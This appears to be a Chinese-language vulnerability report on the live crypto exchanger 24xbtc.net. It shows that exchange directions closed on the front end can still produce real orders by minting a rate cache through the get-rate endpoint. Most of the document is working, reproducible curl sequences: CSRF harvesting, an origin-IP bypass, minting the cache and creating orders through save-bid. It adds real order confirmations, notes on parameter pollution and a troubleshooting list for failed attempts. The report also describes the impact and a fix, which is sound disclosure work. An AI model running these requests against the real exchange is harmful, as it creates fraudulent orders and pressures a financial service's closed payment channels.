# 24xbtc.net 前端关闭的兑换方向可被 get-rate 自铸 cache 绕过建单（направление недоступно 只在渲染层生效）

## 0. 一句话
`/obmen_{GIVE}_to_{RECV}` 只在模板层判断方向是否开放；`POST /exchanger/steps/get-rate` 不做方向白名单，对关闭方向照常计算 rate 并铸造可用的 `Bid[cache]`，凭它 `POST /exchanger/steps/save-bid` 即 302 建成真实订单并下发支付/打款指令。已实测覆盖 UAH/KZT 入金方向（8 条）与法币下发方向 BTC→OSDBUAH（本轮新增）；金额严格 = cache rate × giveValue（无放大）。

## 1. 判据：确认某方向"已关闭"

### 1.1 渲染层（快，但只是表象）
```
GET /obmen_BTC_to_OSDBUAH → 200 / 29570B，正文含「Направление, в данный момент, недоступно!」，<form> 数 = 0、无 name="Bid[cache]"、无 _csrf-site
GET /obmen_BTC_to_USDC    → 200 / 57274B，hidden 字段齐全                      ← OPEN 对照
```
`grep -q 'недоступно' page.html` ⇒ 渲染层关闭。
已实测关闭：P24UAH_to_BTC、BTC_to_P24UAH、CARDUAH_to_BTC、MONOBUAH_to_BTC、RFBUAH_to_BTC、ACUAH_to_BTC、USBUAH_to_BTC、CARDKZT_to_BTC（UAH/KZT 侧）+ BTC_to_OSDBUAH（本轮，法币下发侧）。
OPEN 对照：BTC→CARDUAH/MONOBUAH/RFBUAH/ACUAH/USBUAH/CARDKZT、BTC↔USDC、BTC↔ETH、BTC↔TON。sitemap 有 953 条兑换对，未全量扫。

### 1.2 业务层权威：pair-formation 的 receive 白名单
```
POST /exchanger/steps/pair-formation?new=1
Header: X-CSRF-Token: <token>
body (form): data={"giveId":6,"receiveId":59}
→ 200 / 9531B JSON，receive 币种 id 共 36 个：
25,33,34,35,39,53,54,56,57,59,80,81,82,83,84,85,87,88,89,90,91,92,93,94,95,96,98,99,100,101,104,105,106,107,108,109
逐字不含 9(OSDBUAH) / 10(PMBBUAH) / 4(P24UAH)
```
用法：给定 `giveId`，看返回的 receive 白名单里是否有目标 `receiveId`。不在 ⇒ 业务上未开放；此时 get-rate 仍会回非零 rate —— 这就是缺口。
（该白名单也可反过来当"哪些方向真能建单"的权威判据，比逐页 grep「недоступно」省请求。）

## 2. 复现 A：BTC → OSDBUAH（法币下发侧关闭方向，本轮新增）
```bash
H='https://<换汇站>'; IP=<源站IP>; UA="$ARTEX_UA"; J=cj.txt
# ① 任意 OPEN 页取站点级 CSRF（关闭页没有表单，拿不到 _csrf-site）
curl -sk --noproxy '*' --resolve <host>:443:$IP -A "$UA" -c $J "$H/obmen_BTC_to_USDC" -o p.html
CSRF=$(grep -o 'name="_csrf-site" value="[^"]*"' p.html | head -1 | sed 's/.*value="//;s/"$//')

# ② 为「关闭方向」铸 cache（pair 参数非必需；必须带 XHR + Accept，否则 200/0B）
curl -sk --noproxy '*' --resolve <host>:443:$IP -A "$UA" -b $J \
  -H 'X-Requested-With: XMLHttpRequest' -H 'Accept: application/json' \
  -X POST "$H/exchanger/steps/get-rate" \
  --data-urlencode "_csrf-site=$CSRF" \
  --data-urlencode 'giveCurrency=6' --data-urlencode 'receiveCurrency=9'
#  → 200 / 68B {"rate":3148088.4054086525,"cache":"<CACHE>"}

# ③ 用该 cache 建单（最小额 / 一次性邮箱 / 自控占位收款地址）
curl -sk --noproxy '*' --resolve <host>:443:$IP -A "$UA" -b $J -c $J -D h.txt -o /dev/null \
  -X POST "$H/exchanger/steps/save-bid" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://<host>/obmen_BTC_to_OSDBUAH' -H 'Origin: https://<host>' \
  --data-urlencode "_csrf-site=$CSRF" \
  --data-urlencode 'Bid[giveCurrency]=6' --data-urlencode 'Bid[receiveCurrency]=9' \
  --data-urlencode 'Bid[giveValue]=0.005' --data-urlencode 'Bid[receiveValue]=0' \
  --data-urlencode 'Bid[recipientAddress]=<SELF_ADDR>' \
  --data-urlencode 'Bid[clientEmail]=<SELF_MAIL>' \
  --data-urlencode 'Bid[activeBox]=1' \
  --data-urlencode "Bid[cache]=<CACHE>"
#  → HTTP/1.1 302 Found, Content-Length: 0, Location: https://<host>/order/<TOKEN>

# ④ 全新无 Cookie 会话核对（排除会话态假象）
curl -sk --noproxy '*' --resolve <host>:443:$IP -A "$UA" "$H/order/<TOKEN>"
#  → 200 / 33026B
#    Заявка: 7984588 / Отдаете: 0.005 BTC / Получаете: 15740.44 OSDBUAH
#    Оператор сообщит Вам реквизиты для пополнения.
#    Оператор произведет выплату в течение 30 минут.
```
判据：订单页在**全新无 Cookie** 会话可见 + 金额严格 = cache rate × giveValue ⇒ 真实落库，且对一条前端标为关闭的**下发**方向给出了 30 分钟打款承诺。

## 3. 复现 B：UAH 侧关闭方向（原有证据）
```bash
# get-rate(4→6) → {"rate":2.3507972263531225e-7,"cache":"<CACHE>"}   [200/71B]
# save-bid(4→6, giveValue=1000) → 302 Location https://<host>/order/sej-XmisJS
# 无 Cookie 订单页 → 200/33043B「Отдаете: 1000 P24UAH / Получаете: 0.000235 BTC」
# 反向 get-rate(6→4) → save-bid(6→4, 0.005) → 302 /order/xjCqgCEKQB
#   → 「0.005 BTC / 15902.09 P24UAH」
```

## 4. 金额口径
落库 receive 严格 = **cache 铸造时的 rate × giveValue**：
- 1000 × 2.3507972263531225e-7 = 0.00023508 → 落库 0.000235 BTC ✔
- 0.005 × 3180418.9944813293 = 15902.09 → 落库 15902.09 P24UAH ✔
- 0.005 × 3148088.4054086525 = 15740.44 → 落库 15740.44 OSDBUAH ✔
无放大。危害在「方向可用性」而非「汇率」。

## 5. 边界 / 已证否（同轮已测，别重复）
### 5.1 关闭的 crypto→crypto 方向不可建单（负面对照）
```
get-rate giveCurrency=93&receiveCurrency=34 → 200 {"rate":0,"cache":"..."}
save-bid 同方向 + 该 cache              → HTTP 500 / 27273B「Что-то пошло не так」
（105→89、105→6 两组结果一致）
```
⇒ crypto→crypto 关闭方向 rate=0，业务层随后拒绝建单；本缺口专属法币侧（9/10/4）关闭方向。

### 5.2 cache 本身的强度（不是弱类型）
- 弱类型 cache（false / 0 / "" / "0" / [] / null / true / 1 / 空键 / 缺键 / "0x0"）→ 10/10 全 500 + 27273B
- 真 cache 加前后空白 / 尾换行 / 全大写 → 全 500 ⇒ 逐字节严格比较，不走 trim / 大小写不敏感 / 弱比较
- 数组包裹真值 `Bid[cache][]=C` → 500 ⇒ 无 array 类型混淆
- 参数污染：`cache=真值&cache=false` → 500（取最后一个值）；`cache=false&cache=真值` → 302 ⇒ 服务端取最后同名参数
- 跨方向复用 cache（4→6 的 cache 用于 6→4）→ 500 ⇒ cache 内编码 direction，方向绑定有效
- 关闭方向配弱类型 cache（false/0/空/真 BTC cache）→ 全 500

## 6. 常见失败原因
1. 借用了 OPEN 页的 cache 去打关闭方向 → 500（pair 不匹配）。
2. get-rate 缺 `X-Requested-With: XMLHttpRequest` + `Accept: application/json` → 200 / 0 字节（看起来像"接口不可用"）。
3. 缺 `_csrf-site` → 400 / 27273B。
4. 用关闭页去取 CSRF → 页面无表单，拿不到。
5. 拿 crypto→crypto 关闭方向验证 → rate=0 直接建单失败，误判为"缺口不存在"（应选法币侧方向）。

## 7. 影响 / 修复
- 影响：前端把法币入金与法币下发方向标为不可用（停摆/无储备/合规关闭）时，后端仍允许匿名创建真实订单并下发「向客服索取收款账号→转账→告知已付」或「30 分钟内打款」的指令与倒计时；按指令操作会造成资金滞留/客服被迫人工兑付。无汇率放大，但可被用来对已停摆通道施压、制造客服工单与账面订单。
- 修复：`get-rate` 与 `save-bid` 共用同一份方向白名单（按 pair 的 enabled 状态），而不是只在模板层判断；或对 get-rate 关闭方向直接返回与不合法币种一致的 0 字节。

## 8. 关联
- 同站弱类型 cache 绕过已证否（14 次全 500），cache 是「逐字节精确匹配 + pair/方向绑定」的强校验。
- cache 封存铸造时 rate、TTL 1.5~5.5 分钟内可无限复用（另一条 medium）。
- 检索词：24xbtc、направление недоступно、direction disabled、get-rate、Bid[cache]、save-bid、pair-formation、обменник、方向开关、渲染层校验、OSDBUAH、法币下发。